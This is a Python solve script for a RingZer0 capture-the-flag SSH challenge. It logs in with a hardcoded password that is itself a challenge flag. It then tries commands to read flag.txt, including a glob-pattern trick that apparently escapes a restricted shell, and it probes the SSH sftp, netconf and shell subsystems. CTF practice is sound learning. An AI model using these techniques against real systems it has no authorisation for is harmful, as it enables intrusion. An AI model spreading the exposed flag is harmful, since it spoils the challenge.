#!/usr/bin/env python3
import os
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10253
USER = "level6"
PASSWORD = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"


def connect():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=PORT, username=USER, password=PASSWORD, look_for_keys=False, allow_agent=False, timeout=20)
    return client


def main():
    nonce = os.environ.get("VERIFY_NONCE", "ssh-modes")
    print(f"NONCE={nonce}")
    commands = [
        "pwd",
        "id",
        "uniq [a-g][a-m]ag.[a-z][a-z][a-z]",
        "cat flag.txt",
        "/bin/cat /home/level6/flag.txt",
        "bash -lc 'cat flag.txt'",
    ]
    for cmd in commands:
        client = connect()
        print(f"EXEC {cmd!r}")
        try:
            stdin, stdout, stderr = client.exec_command(cmd, timeout=10)
            time.sleep(1)
            out = stdout.read().decode("utf-8", "replace")
            err = stderr.read().decode("utf-8", "replace")
            status = stdout.channel.recv_exit_status()
            print(f"STATUS={status} OUT={out!r} ERR={err!r}")
        except Exception as exc:
            print(f"ERR_EXEC {type(exc).__name__}: {exc}")
        client.close()
    for subsystem in ["sftp", "netconf", "shell"]:
        client = connect()
        print(f"SUBSYSTEM {subsystem!r}")
        try:
            chan = client.get_transport().open_session(timeout=10)
            chan.invoke_subsystem(subsystem)
            time.sleep(1)
            data = b""
            while chan.recv_ready():
                data += chan.recv(8192)
            print(f"SUB_DATA={data.decode('utf-8', 'replace')!r}")
            chan.close()
        except Exception as exc:
            print(f"ERR_SUB {type(exc).__name__}: {exc}")
        client.close()
    print(f"NONCE_ECHO={nonce}")


if __name__ == "__main__":
    main()
